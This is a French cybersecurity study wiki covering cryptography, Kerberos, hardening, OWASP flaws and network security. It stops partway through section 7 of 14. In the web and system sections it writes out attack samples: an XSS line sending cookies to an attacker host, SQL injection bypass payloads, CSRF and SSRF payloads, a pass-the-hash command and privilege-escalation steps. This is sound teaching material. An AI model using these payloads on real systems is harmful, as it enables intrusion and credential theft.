# Wiki Cybersécurité — Fondamentaux Essentiels

> Notes de référence pour consolider les fondations techniques et conceptuelles de la cybersécurité. 

---

## Table des matières

1. [Cryptographie & PKI](#1-cryptographie--pki)
2. [Modèle OSI & Protocoles réseau](#2-modèle-osi--protocoles-réseau)
3. [IAM & Authentification](#3-iam--authentification)
4. [Sécurité des systèmes (Linux / Windows / AD)](#4-sécurité-des-systèmes-linux--windows--ad)
5. [Sécurité Web & OWASP Top 10](#5-sécurité-web--owasp-top-10)
6. [Cryptanalyse & Attaques crypto](#6-cryptanalyse--attaques-crypto)
7. [Sécurité réseau & Infrastructure](#7-sécurité-réseau--infrastructure)
8. [Cloud Security](#8-cloud-security)
9. [Sécurité Offensive — Méthodologie & Outils](#9-sécurité-offensive--méthodologie--outils)
10. [DFIR — Réponse à incident & Forensics](#10-dfir--réponse-à-incident--forensics)
11. [GRC — Gouvernance, Risque & Conformité](#11-grc--gouvernance-risque--conformité)
12. [Threat Intelligence & MITRE ATT&CK](#12-threat-intelligence--mitre-attck)
13. [Sécurité des données & RGPD](#13-sécurité-des-données--rgpd)
14. [Glossaire des termes clés](#14-glossaire-des-termes-clés)

---

## 1. Cryptographie & PKI

### 1.1 Concepts fondamentaux

La cryptographie est le socle de toute la sécurité numérique. Elle garantit **confidentialité**, **intégrité**, **authenticité** et **non-répudiation**.

| Propriété | Définition |
|-----------|-----------|
| Confidentialité | Seul le destinataire légitime peut lire le message |
| Intégrité | Le message n'a pas été altéré en transit |
| Authenticité | L'expéditeur est bien celui qu'il prétend être |
| Non-répudiation | L'expéditeur ne peut pas nier avoir envoyé le message |

### 1.2 Chiffrement symétrique

Un seul et même secret est partagé entre les deux parties. Rapide, adapté aux gros volumes de données.

**Algorithmes principaux :**

| Algo | Taille de clé | Usage |
|------|--------------|-------|
| AES-128 | 128 bits | Chiffrement standard (suffisant) |
| AES-256 | 256 bits | Chiffrement haute sécurité |
| ChaCha20 | 256 bits | Alternative AES sur mobile/IoT |
| 3DES | 168 bits | Legacy, obsolète |
| DES | 56 bits | Cassé depuis 1998, interdit |

**Modes d'opération AES (critiques à connaître) :**

- **ECB (Electronic Codebook)** : chaque bloc chiffré indépendamment. INTERDIT en production, les patterns visuels subsistent.
- **CBC (Cipher Block Chaining)** : chaque bloc XORé avec le précédent. Nécessite un IV aléatoire.
- **GCM (Galois/Counter Mode)** : mode authenticated encryption. Chiffrement + MAC en un seul passage. Standard actuel.
- **CTR (Counter)** : transforme AES en stream cipher. IV = nonce + compteur.

> Je retiens : **AES-256-GCM est le choix par défaut en 2025**. Si je vois ECB dans un audit, c'est une vulnérabilité critique.

### 1.3 Chiffrement asymétrique

Deux clés mathématiquement liées : une publique (diffusable), une privée (secrète). Repose sur des problèmes mathématiques difficiles à inverser.

| Algorithme | Base mathématique | Usage principal | Longueur recommandée |
|-----------|------------------|----------------|---------------------|
| RSA | Factorisation de grands entiers | Signature, chiffrement clé | 2048 bits minimum (4096 conseillé) |
| ECDSA | Courbe elliptique | Signature | 256 bits (équivalent RSA 3072) |
| ECDH | Courbe elliptique | Échange de clé Diffie-Hellman | 256 bits |
| Ed25519 | Courbe de Bernstein | Signature SSH, tokens | 256 bits |
| Diffie-Hellman | Logarithme discret | Échange de clé (TLS) | 2048 bits min |

**Principe de fonctionnement RSA simplifié :**

1. Je génère deux grands nombres premiers p et q
2. n = p × q (module RSA, public)
3. La clé privée permet de "défaire" ce que la clé publique fait
4. Sécurité = impossibilité pratique de factoriser n en retrouvant p et q

### 1.4 Fonctions de hachage

Fonctions à sens unique : l'entrée produit un digest de taille fixe, irréversible, déterministe.

| Algo | Taille digest | Statut |
|------|--------------|--------|
| MD5 | 128 bits | Cassé (collisions triviales), interdit pour sécurité |
| SHA-1 | 160 bits | Cassé (collision 2017), interdit |
| SHA-256 | 256 bits | Standard actuel |
| SHA-384 | 384 bits | Usage haute sécurité |
| SHA-512 | 512 bits | Usage haute sécurité |
| SHA-3 | 224/256/384/512 bits | Alternative structurelle à SHA-2 |
| BLAKE2 | Variable | Ultra-rapide, usage moderne |
| bcrypt / Argon2 | Variable | Hachage de mots de passe uniquement |

> **Règle critique** : je ne hache JAMAIS un mot de passe avec SHA-256 seul. J'utilise bcrypt, scrypt ou Argon2 qui sont des fonctions de dérivation de clé (KDF) avec facteur de coût et sel intégré.

**Pourquoi les KDF pour les mots de passe :**
- Ajoutent un **sel** (salt) : valeur aléatoire unique par utilisateur, rend les rainbow tables inutiles
- Ajoutent un **coût** (iterations, mémoire) : ralentit intentionnellement le calcul, rend le brute force coûteux
- Argon2id est le standard actuel (vainqueur Password Hashing Competition 2015)

### 1.5 HMAC et MAC

Un **MAC (Message Authentication Code)** garantit l'intégrité ET l'authenticité d'un message.

```
HMAC(K, message) = H((K ⊕ opad) || H((K ⊕ ipad) || message))
```

- H = fonction de hachage (SHA-256 généralement)
- K = clé secrète partagée
- opad / ipad = constantes de padding

Usage : validation de tokens JWT (côté serveur), vérification d'intégrité des webhooks.

### 1.6 TLS — Transport Layer Security

TLS est le protocole qui sécurise la quasi-totalité des communications internet (HTTPS = HTTP + TLS).

**Versions et statut :**

| Version | Statut |
|---------|--------|
| SSL 2.0 / 3.0 | Obsolète, cassé, interdit |
| TLS 1.0 | Obsolète, déprécié (RFC 8996) |
| TLS 1.1 | Obsolète, déprécié (RFC 8996) |
| TLS 1.2 | Encore largement déployé, acceptable |
| TLS 1.3 | Standard actuel, obligatoire pour les nouveaux systèmes |

**TLS 1.3 — Handshake (connexion en 1 RTT) :**

```
Client                          Serveur
  |                               |
  |--- ClientHello -------------->|   (key_share, supported ciphers)
  |<-- ServerHello + Certificate-|   (key_share, certificat)
  |<-- Finished ------------------|
  |--- Finished ----------------->|
  |=== Données chiffrées ========|
```

Améliorations TLS 1.3 vs 1.2 :
- Suppression des algorithmes faibles (RSA static, DH < 2048, RC4, 3DES)
- Forward Secrecy obligatoire (ECDHE)
- Handshake réduit à 1 RTT (vs 2 RTT)
- 0-RTT possible pour la reprise de session (attention aux attaques replay)

**Cipher suites TLS 1.3 (les seules valides) :**
- `TLS_AES_256_GCM_SHA384`
- `TLS_AES_128_GCM_SHA256`
- `TLS_CHACHA20_POLY1305_SHA256`

### 1.7 PKI — Infrastructure à Clé Publique

La PKI permet de lier une clé publique à une identité de façon vérifiable. C'est le système de confiance qui sous-tend HTTPS, la signature de code, les cartes à puce, etc.

**Composants d'une PKI :**

| Composant | Rôle |
|-----------|------|
| CA (Certificate Authority) | Émet et signe les certificats |
| Root CA | Sommet de la chaîne de confiance, offline par sécurité |
| Intermediate CA | CA intermédiaire, signe les certificats finaux |
| RA (Registration Authority) | Vérifie l'identité avant émission |
| CRL (Certificate Revocation List) | Liste des certificats révoqués |
| OCSP (Online Certificate Status Protocol) | Vérification en temps réel du statut |

**Structure d'un certificat X.509 :**

```
Version          : v3
Serial Number    : 0x1234ABCD
Issuer           : CN=Let's Encrypt R3
Validity         : 2025-01-01 / 2025-04-01
Subject          : CN=example.com
Public Key       : RSA 2048 / EC P-256
Extensions       :
  - Subject Alternative Names (SAN)
  - Key Usage / Extended Key Usage
  - CRL Distribution Points
  - Authority Information Access (OCSP)
Signature        : SHA256WithRSA
```

**Chaîne de confiance :**

```
[Root CA — auto-signé — dans le trust store OS/navigateur]
    ↓ signe
[Intermediate CA]
    ↓ signe
[Certificat end-entity (leaf)]
    → présenté par le serveur lors du handshake TLS
```

**Types de certificats (par niveau de validation) :**

| Type | Validation | Usage |
|------|-----------|-------|
| DV (Domain Validated) | Contrôle du domaine uniquement | HTTPS standard |
| OV (Organization Validated) | Vérification de l'organisation | Sites d'entreprises |
| EV (Extended Validation) | Vérification juridique poussée | Banques, institutions |
| Wildcard | *.example.com | Sous-domaines multiples |
| SAN | Noms alternatifs multiples | Multi-domaines |

**PKCS standards clés :**

| Standard | Contenu |
|---------|---------|
| PKCS#1 | Format RSA |
| PKCS#7 / CMS | Enveloppe cryptographique signée/chiffrée |
| PKCS#8 | Format clé privée (PEM) |
| PKCS#10 | Format CSR (Certificate Signing Request) |
| PKCS#12 | Bundle clé + certificat (fichier .pfx / .p12) |

---

## 2. Modèle OSI & Protocoles réseau

### 2.1 Les 7 couches OSI

| Couche | Nom | Données | Exemples de protocoles | Équipements |
|--------|-----|---------|----------------------|------------|
| 7 | Application | Données | HTTP, HTTPS, DNS, SMTP, FTP, SSH | — |
| 6 | Présentation | Données | TLS/SSL, JPEG, ASCII | — |
| 5 | Session | Données | NetBIOS, RPC, SOCKS | — |
| 4 | Transport | Segments / Datagrammes | TCP, UDP, QUIC | Firewall L4 |
| 3 | Réseau | Paquets | IP, ICMP, OSPF, BGP | Routeur |
| 2 | Liaison | Trames | Ethernet, ARP, 802.11 (Wi-Fi) | Switch, Bridge |
| 1 | Physique | Bits | Câble cuivre, fibre, ondes radio | Hub, câble |

**Mnémotechnique :** "All People Seem To Need Data Processing" (Application → Physique)

### 2.2 TCP vs UDP

| Caractéristique | TCP | UDP |
|----------------|-----|-----|
| Connexion | Orienté connexion (3-way handshake) | Sans connexion |
| Fiabilité | Accusés de réception, retransmission | Aucune garantie |
| Ordre | Garanti | Non garanti |
| Contrôle de flux | Oui | Non |
| Overhead | Élevé | Faible |
| Usages | HTTP/S, SSH, SMTP, FTP | DNS, DHCP, VoIP, streaming |

**TCP 3-way handshake :**
```
Client → SYN         → Serveur
Client ← SYN-ACK     ← Serveur
Client → ACK         → Serveur
[Connexion établie]
```

**Drapeaux TCP (flags) importants en sécurité :**

| Flag | Usage offensif |
|------|---------------|
| SYN | SYN flood (DDoS), SYN scan (Nmap) |
| RST | Réinitialisation forcée, TCP RST attack |
| FIN | FIN scan (furtif) |
| PSH+URG | Détection d'anomalies IDS |
| NULL | Null scan Nmap |

### 2.3 Protocoles essentiels

**DNS (port 53, UDP/TCP) :**

```
Types d'enregistrements :
A      → IPv4
AAAA   → IPv6
CNAME  → Alias
MX     → Mail server
TXT    → Texte libre (SPF, DKIM, vérifications)
NS     → Serveur de noms
PTR    → Résolution inverse
SRV    → Services (Kerberos, SIP)
SOA    → Start of Authority
```

Attaques DNS : DNS spoofing, DNS cache poisoning, DNS amplification (DDoS), DNS tunneling (C2), Zone transfer non sécurisé (AXFR).

**DHCP (ports 67/68 UDP) :**
Attribution automatique d'adresse IP. Attaques : DHCP starvation, DHCP spoofing (rogue server → MITM).

**HTTP/HTTPS :**
Voir section 5 (Sécurité Web).

**SMTP / IMAP / POP3 :**
- SMTP : port 25 (serveur-serveur), 587 (client-serveur avec STARTTLS), 465 (SMTPS)
- IMAP : port 143 / 993 (TLS)
- POP3 : port 110 / 995 (TLS)

**SSH (port 22) :**
Protocole de connexion distante chiffrée. Authentification par mot de passe (déconseillé) ou paire de clés.

```bash
# Génération d'une paire de clés SSH sécurisée
ssh-keygen -t ed25519 -C "commentaire"

# Configuration sshd_config (hardening minimal)
PasswordAuthentication no
PermitRootLogin no
MaxAuthTries 3
Protocol 2
```

### 2.4 Ports critiques à connaître

| Port | Protocole | Service |
|------|-----------|---------|
| 21 | TCP | FTP (non chiffré) |
| 22 | TCP | SSH |
| 23 | TCP | Telnet (non chiffré, obsolète) |
| 25 | TCP | SMTP |
| 53 | UDP/TCP | DNS |
| 80 | TCP | HTTP |
| 110 | TCP | POP3 |
| 143 | TCP | IMAP |
| 443 | TCP | HTTPS |
| 445 | TCP | SMB (Windows file sharing) |
| 3389 | TCP | RDP (Remote Desktop) |
| 3306 | TCP | MySQL |
| 5432 | TCP | PostgreSQL |
| 8080 / 8443 | TCP | HTTP/HTTPS alternatifs |
| 1433 | TCP | MSSQL |
| 27017 | TCP | MongoDB |

> **En pentest** : les ports 22, 445, 3389, 1433, 3306 sont mes premières cibles sur un scan réseau. Chacun ouvre des vecteurs d'attaque distincts.

---

## 3. IAM & Authentification

### 3.1 Concepts fondamentaux

**AAA Framework :**
- **Authentication** : qui es-tu ? (vérification d'identité)
- **Authorization** : que peux-tu faire ? (gestion des droits)
- **Accounting** : qu'as-tu fait ? (journalisation)

**Facteurs d'authentification :**

| Facteur | Description | Exemples |
|---------|-------------|---------|
| Connaissance | Ce que je sais | Mot de passe, PIN, question secrète |
| Possession | Ce que j'ai | Token OTP, carte à puce, clé FIDO2 |
| Inhérence | Ce que je suis | Empreinte, iris, visage |
| Localisation | Où je suis | Géolocalisation, réseau |
| Comportement | Comment j'agis | Frappe clavier, déplacement souris |

**MFA (Multi-Factor Authentication)** : combinaison d'au moins 2 facteurs de catégories différentes.

### 3.2 Protocoles d'authentification web

**OAuth 2.0 :**
Framework d'autorisation (pas d'authentification). Permet à une application tierce d'accéder à des ressources au nom d'un utilisateur sans partager ses credentials.

```
Acteurs :
- Resource Owner  : l'utilisateur
- Client          : l'application tierce
- Authorization Server : serveur qui émet les tokens (ex: Google, Azure AD)
- Resource Server : API exposant les données

Flows principaux :
- Authorization Code (+ PKCE) : web apps avec backend → recommandé
- Client Credentials          : machine-to-machine (pas d'utilisateur)
- Device Code                 : appareils sans clavier (TV, IoT)
- Implicit                    : OBSOLÈTE, ne pas utiliser
```

**OpenID Connect (OIDC) :**
Couche d'identité au-dessus d'OAuth 2.0. Ajoute un **ID Token** (JWT) contenant les infos de l'utilisateur authentifié.

```
Tokens OIDC :
- ID Token     : JWT signé, contient claims identité (sub, email, name, iat, exp)
- Access Token : accès aux API (opaque ou JWT selon le serveur)
- Refresh Token: renouveler l'access token sans ré-authentification
```

**SAML 2.0 (Security Assertion Markup Language) :**
Standard XML pour le SSO (Single Sign-On) en entreprise. Dominant dans les environnements legacy et gouvernementaux.

```
Acteurs :
- Identity Provider (IdP) : authentifie l'utilisateur (ex: Azure AD, Okta)
- Service Provider (SP)   : l'application cible

Flow SP-initiated :
1. Utilisateur accède à SP
2. SP redirige vers IdP
3. Utilisateur s'authentifie sur IdP
4. IdP renvoie une SAML Assertion signée (XML)
5. SP valide la signature et crée la session
```

**Comparaison OAuth2 / OIDC / SAML :**

| Critère | OAuth2 | OIDC | SAML |
|---------|--------|------|------|
| Format token | JSON/JWT | JWT | XML |
| Usage principal | Authorization | Authentication | SSO Enterprise |
| Environnement | Web/Mobile | Web/Mobile | Enterprise |
| Complexité | Moyenne | Moyenne | Élevée |

### 3.3 JSON Web Token (JWT)

Structure d'un JWT :

```
[Header].[Payload].[Signature]

Header (Base64URL) :
{
  "alg": "RS256",
  "typ": "JWT"
}

Payload (Base64URL) :
{
  "sub": "1234567890",
  "name": "Pierre Menard",
  "iat": 1516239022,
  "exp": 1516242622,
  "roles": ["admin"]
}

Signature :
RS256(base64(header) + "." + base64(payload), private_key)
```

**Vulnérabilités JWT critiques :**

| Vulnérabilité | Description | Impact |
|--------------|-------------|--------|
| `alg: none` | Serveur accepte tokens non signés | Forge totale |
| Confusion RS256 → HS256 | Clé publique utilisée comme secret HMAC | Forge totale |
| Faible secret HMAC | Secret HS256 crackable par dictionnaire | Forge totale |
| Absence de vérification `exp` | Tokens expirés acceptés | Replay attack |
| Données sensibles dans payload | Payload non chiffré (Base64URL seulement) | Information disclosure |

### 3.4 Kerberos (Active Directory)

Protocole d'authentification par tickets, utilisé dans tous les environnements Windows AD.

**Composants :**
- **KDC (Key Distribution Center)** : serveur d'authentification central (Domain Controller)
- **AS (Authentication Service)** : émet le TGT
- **TGS (Ticket Granting Service)** : émet les tickets de service
- **TGT (Ticket Granting Ticket)** : ticket maître, valide en général 10h
- **ST (Service Ticket)** : accès à un service spécifique

**Flow Kerberos simplifié :**

```
Client    →  AS  : AS-REQ (KRB_AS_REQ) — username + timestamp chiffré avec hash mdp
Client    ←  AS  : AS-REP (KRB_AS_REP) — TGT chiffré avec clé krbtgt

Client    →  TGS : TGS-REQ — TGT + demande de service
Client    ←  TGS : TGS-REP — Service Ticket chiffré avec clé du compte de service

Client    →  Service : AP-REQ — Service Ticket
Client    ←  Service : AP-REP — accès accordé
```

**Attaques Kerberos (essentielles à connaître) :**

| Attaque | Mécanisme | Outil |
|---------|-----------|-------|
| Kerberoasting | Requête TGS sur comptes de service → crack offline | Rubeus, GetUserSPNs.py |
| AS-REP Roasting | Utilisateurs sans pre-auth → récupère hash crackable | Rubeus, GetNPUsers.py |
| Pass-the-Ticket (PtT) | Réutilisation d'un ticket volé | Mimikatz |
| Golden Ticket | Forge de TGT avec hash krbtgt | Mimikatz |
| Silver Ticket | Forge de ST avec hash du compte de service | Mimikatz |
| Overpass-the-Hash | Hash NTLM → TGT Kerberos | Mimikatz |

### 3.5 NTLM et Pass-the-Hash

NTLM est l'ancien protocole d'authentification Windows, encore présent dans de nombreux réseaux.

**Flow NTLM :**
```
Client → Serveur : NTLM Negotiate
Serveur → Client : Challenge (nombre aléatoire)
Client → Serveur : Response = HMAC-MD5(NT_hash, Challenge)
```

**Pass-the-Hash (PtH) :**
Le hash NTLM peut être utilisé directement sans connaître le mot de passe en clair pour s'authentifier. Raison : le protocole envoie le hash, pas le mot de passe.

```bash
# Exemple avec impacket
psexec.py -hashes :aad3b435b51404eeaad3b435b51404ee:hash_ntlm DOMAIN/user@cible
```

### 3.6 Active Directory — Architecture et sécurité

**Concepts clés AD :**

| Concept | Description |
|---------|-------------|
| Domain | Périmètre administratif (ex: corp.acme.com) |
| Forest | Ensemble de domaines avec trust racine commun |
| OU (Organizational Unit) | Conteneur pour GPO |
| GPO (Group Policy Object) | Politiques appliquées aux objets AD |
| Trust | Relation de confiance entre domaines |
| SID | Security Identifier, unique par objet |
| ACL / DACL | Contrôle d'accès aux objets AD |

**Groupes privilégiés critiques (à surveiller en audit) :**

| Groupe | Niveau de risque |
|--------|----------------|
| Domain Admins | Critique — contrôle total du domaine |
| Enterprise Admins | Critique — contrôle de la forêt |
| Schema Admins | Critique — modifie le schéma AD |
| Backup Operators | Élevé — peut lire tous les fichiers |
| Account Operators | Élevé — gestion des comptes |
| Server Operators | Élevé — accès aux serveurs membres |

**BloodHound / SharpHound :** outils d'analyse des chemins d'attaque dans AD. Visualisent les ACL permissives et les chemins vers Domain Admin.

---

## 4. Sécurité des systèmes (Linux / Windows / AD)

### 4.1 Hardening Linux

**Principe du moindre privilège :**
Chaque processus, utilisateur, service ne doit avoir accès qu'aux ressources strictement nécessaires.

**Checklist hardening Linux (prioritaire) :**

```bash
# 1. Mises à jour
apt update && apt upgrade -y

# 2. SSH hardening (/etc/ssh/sshd_config)
PermitRootLogin no
PasswordAuthentication no
MaxAuthTries 3
AllowUsers utilisateur_specifique

# 3. Désactiver les services inutiles
systemctl disable bluetooth cups avahi-daemon

# 4. Firewall (UFW)
ufw default deny incoming
ufw default allow outgoing
ufw allow 22/tcp
ufw enable

# 5. Permissions SUID/SGID (lister)
find / -perm -4000 -type f 2>/dev/null   # SUID
find / -perm -2000 -type f 2>/dev/null   # SGID

# 6. Comptes et mots de passe
passwd -l root                            # Verrouiller root
grep ":0:" /etc/passwd                    # Comptes UID 0 (doivent être uniques)
cat /etc/sudoers                          # Vérifier les droits sudo
```

**Permissions Linux — rappel :**

```
-rwxr-xr-x  1  user  group  4096  fichier
 |||------
 |||└── Autres : r-x (5)
 ||└─── Groupe : r-x (5)
 |└──── Owner  : rwx (7)
 └───── Type   : - (fichier), d (dossier), l (lien)

Calcul octal :
r = 4, w = 2, x = 1
rwx = 7, rw- = 6, r-x = 5, r-- = 4

SUID (4000) : s'exécute avec les droits du propriétaire
SGID (2000) : s'exécute avec les droits du groupe
Sticky (1000) : seul le propriétaire peut supprimer (ex: /tmp)
```

### 4.2 Hardening Windows

**GPO essentielles (Group Policy) :**

| Politique | Valeur recommandée |
|-----------|-------------------|
| Longueur minimale mot de passe | 12 caractères |
| Complexité mot de passe | Activée |
| Verrouillage de compte | 5 tentatives |
| NTLMv1 | Désactivé |
| SMBv1 | Désactivé |
| WDigest | Désactivé (empêche stockage mdp en clair en mémoire) |
| Credential Guard | Activé |
| LAPS | Déployé sur tous les postes |

**Windows Defender & outils intégrés :**
- **Windows Defender ATP (Defender for Endpoint)** : EDR Microsoft
- **Windows Firewall** : pare-feu intégré, toujours activer
- **AppLocker / WDAC** : whitelist d'exécution d'applications
- **BitLocker** : chiffrement de disque
- **Audit Policy** : journalisation des événements de sécurité

**Event IDs critiques à surveiller :**

| Event ID | Description |
|----------|-------------|
| 4624 | Connexion réussie |
| 4625 | Échec de connexion |
| 4648 | Connexion avec credentials explicites |
| 4720 | Création de compte |
| 4728 | Ajout d'un membre à un groupe global |
| 4732 | Ajout d'un membre à un groupe local |
| 4756 | Ajout à un groupe universel |
| 7045 | Nouveau service installé |
| 4697 | Service installé |
| 4104 | Exécution de script PowerShell |

### 4.3 Privilege Escalation — techniques courantes

**Linux PrivEsc :**

```bash
# 1. Sudo mal configuré
sudo -l                                   # lister les droits sudo
# Si (ALL) NOPASSWD: → exécution en root sans mdp

# 2. SUID exploitable
find / -perm -4000 2>/dev/null
# GTFOBins : référence des binaires exploitables
# https://gtfobins.github.io

# 3. Crontab world-writable
cat /etc/crontab
ls -la /etc/cron.*
# Si script writable par tous → remplacer par reverse shell

# 4. Variables PATH non sécurisées
echo $PATH
# Si répertoire writable en tête de PATH → hijacking

# 5. Capabilities Linux
getcap -r / 2>/dev/null
# python3 cap_setuid → privesc immédiate

# 6. Kernel exploit
uname -a                                  # version kernel
searchsploit linux kernel [version]
```

**Windows PrivEsc :**

```powershell
# 1. Services non quotés (Unquoted Service Path)
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows"

# 2. Services avec permissions faibles
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Authenticated Users" *

# 3. AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer

# 4. Tokens (SeImpersonatePrivilege)
whoami /priv
# Si SeImpersonatePrivilege → Juicy Potato / PrintSpoofer / RoguePotato

# 5. Credentials stockés
cmdkey /list
# Certificats, fichiers SAM, LSASS dump
```

---

## 5. Sécurité Web & OWASP Top 10

### 5.1 OWASP Top 10 (2021)

| Rang | Vulnérabilité | Description courte |
|------|--------------|-------------------|
| A01 | Broken Access Control | Contrôles d'accès insuffisants |
| A02 | Cryptographic Failures | Mauvaise gestion de la crypto |
| A03 | Injection | SQLi, XSS, XXE, LDAP injection |
| A04 | Insecure Design | Absence de sécurité by design |
| A05 | Security Misconfiguration | Config par défaut, permissions larges |
| A06 | Vulnerable Components | Dépendances avec CVE connues |
| A07 | Auth Failures | Sessions, passwords mal gérés |
| A08 | Software Integrity Failures | CI/CD non sécurisé, SolarWinds-type |
| A09 | Logging Failures | Absence de journaux exploitables |
| A10 | SSRF | Server-Side Request Forgery |

### 5.2 Injection SQL (SQLi)

**Principe :** insertion de code SQL dans un paramètre non sanitizé qui est exécuté par la base de données.

```sql
-- Requête vulnérable (PHP)
$query = "SELECT * FROM users WHERE username = '" . $_GET['user'] . "'";

-- Payload basique
' OR '1'='1

-- Requête résultante
SELECT * FROM users WHERE username = '' OR '1'='1'
-- Retourne tous les utilisateurs

-- Payload avec commentaire
admin'--
-- SELECT * FROM users WHERE username = 'admin'--' AND password = 'xxx'
-- Le AND password est commenté → bypass authentification
```

**Types de SQLi :**

| Type | Technique | Indicateur |
|------|-----------|-----------|
| In-band (Classic) | Union, Error-based | Résultat visible |
| Blind Boolean | true/false → réponse différente | Réponse différente |
| Blind Time-based | SLEEP() / WAITFOR DELAY | Délai de réponse |
| Out-of-band | DNS/HTTP callback | Exfiltration hors-bande |

**Contremesures :**
- Requêtes préparées (Prepared Statements) avec paramètres liés
- ORM sécurisé
- WAF (Web Application Firewall)
- Moindre privilège sur le compte SQL
- Validation des entrées (whitelist)

### 5.3 XSS — Cross-Site Scripting

**Principe :** injection de scripts malveillants dans des pages web affichées à d'autres utilisateurs.

```javascript
// Réfléchi (Reflected XSS)
// URL: https://site.com/search?q=<script>alert(1)</script>

// Stocké (Stored XSS) — le plus dangereux
// Commentaire en base : <script>document.location='http://attaquant.com/'+document.cookie</script>

// DOM-based XSS
// JavaScript côté client qui injecte directement dans le DOM
document.getElementById('output').innerHTML = location.hash.substring(1); // vulnérable
```

**Contremesures XSS :**
- Encodage de sortie contextuel (HTML entities)
- Content Security Policy (CSP) : restreint les sources de scripts
- Headers : `X-XSS-Protection`, `HttpOnly` sur les cookies
- Validation des entrées

### 5.4 CSRF — Cross-Site Request Forgery

**Principe :** l'attaquant force le navigateur de la victime (authentifiée) à envoyer une requête non souhaitée.

```html
<!-- Sur le site de l'attaquant -->
<img src="https://banque.com/transfer?to=attaquant&amount=10000">
<!-- Si la victime est connectée sur banque.com, la requête s'exécute -->
```

**Contremesures CSRF :**
- Token CSRF (synchronizer token pattern)
- `SameSite` cookie attribute (`Strict` ou `Lax`)
- Double submit cookie
- Vérification du header `Origin` / `Referer`

### 5.5 SSRF — Server-Side Request Forgery

**Principe :** l'attaquant force le serveur à effectuer des requêtes vers des destinations arbitraires (souvent des ressources internes).

```
Payload SSRF basique :
https://api.example.com/fetch?url=http://169.254.169.254/latest/meta-data/
                                   ↑ Metadata AWS EC2 (instance credentials)

Payload pour scanner réseau interne :
https://api.example.com/fetch?url=http://192.168.1.1:80
```

**Impacts SSRF :**
- Lecture des metadata cloud (AWS IMDSv1, GCP metadata server)
- Pivot vers des services internes non exposés
- RCE via services vulnérables internes (Redis, Elasticsearch)
- Contournement de firewall

**Contremesures :**
- Whitelist des URLs/domaines autorisés
- IMDSv2 sur AWS (token nécessaire)
- Isolation réseau (services internes non accessibles depuis l'app)

### 5.6 Headers HTTP de sécurité

```http
# Content Security Policy — restreint les ressources chargées
Content-Security-Policy: default-src 'self'; script-src 'self' cdn.example.com

# Empêche clickjacking
X-Frame-Options: DENY
# ou via CSP : frame-ancestors 'none'

# Empêche MIME sniffing
X-Content-Type-Options: nosniff

# Force HTTPS (HSTS)
Strict-Transport-Security: max-age=31536000; includeSubDomains; preload

# Contrôle les informations partagées en cross-origin
Referrer-Policy: strict-origin-when-cross-origin

# Isolation des ressources
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
```

### 5.7 Cookies — attributs de sécurité

```http
Set-Cookie: session=abc123; 
  Secure;          # Envoi uniquement sur HTTPS
  HttpOnly;        # Inaccessible via JavaScript (contre XSS)
  SameSite=Strict; # Jamais envoyé en cross-site (contre CSRF)
  Path=/;
  Max-Age=3600;
  Domain=example.com
```

---

## 6. Cryptanalyse & Attaques crypto

### 6.1 Attaques sur les algorithmes

| Attaque | Cible | Description |
|---------|-------|-------------|
| Brute force | Tout | Essai exhaustif de toutes les clés/valeurs |
| Dictionnaire | Mots de passe | Essai d'une liste de valeurs probables |
| Rainbow table | Hachés de mdp | Tables précalculées hash → clair |
| Birthday attack | Fonctions de hachage | Exploite les collisions probabilistes |
| BEAST | TLS 1.0/CBC | Attaque sur le chiffrement par blocs |
| POODLE | SSLv3/TLS avec fallback | Downgrade + oracle de padding |
| CRIME/BREACH | TLS + compression | Oracle sur compression HTTP |
| Heartbleed | OpenSSL | Fuite mémoire (buffer over-read) |
| SWEET32 | 3DES/Blowfish | Collision après ~32GB de données |
| ROBOT | RSA PKCS#1 v1.5 | Oracle de déchiffrement RSA |

### 6.2 Attaques Man-in-the-Middle (MITM)

**Vecteurs d'attaque MITM :**

```
ARP Spoofing (LAN) :
Attaquant envoie fausses réponses ARP → associe sa MAC à l'IP de la victime
→ Tout le trafic passe par l'attaquant

SSL Stripping :
Attaquant intercepte HTTP et retire les redirections HTTPS
→ Victime communique en HTTP sans le savoir
Contremesure : HSTS + preload

SSL Pinning bypass :
Interception TLS même avec certificat légitime si l'app ne vérifie pas le certificat attendu
→ Contremesure : Certificate pinning dans les applications
```

**Outils MITM :**
- `arpspoof` / `ettercap` : ARP spoofing
- `mitmproxy` / Burp Suite : proxy MITM
- `sslstrip` : downgrade TLS → HTTP
- `responder` : capture de hash NTLM/NTLMv2 sur le réseau

---

## 7. Sécurité réseau & Infrastructure

### 7.1 Firewall

**Types de firewalls :**

| Type | Couches OSI | Caractéristiques |
|------|------------|-----------------|
| Packet filter | L3/L4 | IP source/dest, port, proto. Stateless. |
| Stateful | L3/L4 | Suit l'état des connexions TCP. |
| Application (WAF, NGFW) | L7 | Inspecte le contenu applicatif. Deep Packet Inspection. |
| Proxy firewall | L7 | Terminaison de la connexion + relay |

**Règles firewall — bonnes pratiques :**
```
1. Default deny (tout interdit sauf ce qui est explicitement autorisé)
2. Règles du plus spécifique au plus général
3. Journalisation des refus
4. Séparation des zones (DMZ, LAN, WAN, OT)
5. Révision régulière des règles (nettoyage des règles orphelines)
```

### 7.2 VPN

**Protocoles VPN :**

| Protocole | Port | Chiffrement | Remarques |
|-----------|------|-------------|-----------|
| OpenVPN | 1194 UDP / 443 TCP | AES-256-GCM | Open source, solide, verbeux |
| WireGuard | 51820 UDP | ChaCha20-Poly1305 | Moderne, ultra-rapide, faible surface d'attaque |
| IPsec/IKEv2 | 500/4500 UDP | AES-256-GCM | Standard entreprise |
| L2TP/IPsec | 1701 UDP | AES | Legacy, acceptable |
| PPTP | 1723 TCP | RC4 | CASSÉ, interdit |

**Zero Trust Network Access (ZTNA) vs VPN :**

| VPN traditionnel | ZTNA |
|-----------------|------|
| "Castle and moat" — confiance totale une fois dans le réseau | Vérification continue de l'identité et du contexte |
| Accès à tout le segment réseau | Accès granulaire à l'application spécifique |
| Implicitement de confiance | Never trust, always verify |
| Lateral movement facilité | Micro-segmentation |

### 7.3 IDS / IPS

| Type | Rôle | Placement |
|------|------|----------|
| NIDS (Network IDS) | Détecte les attaques réseau (signatures/anomalies) | En coupure ou en dérivation |
| HIDS (Host IDS) | Monitore un système spécifique | Agent sur l'hôte |
| IPS | Bloque en temps réel (inline) | En coupure obligatoire |

**Outils open source :**
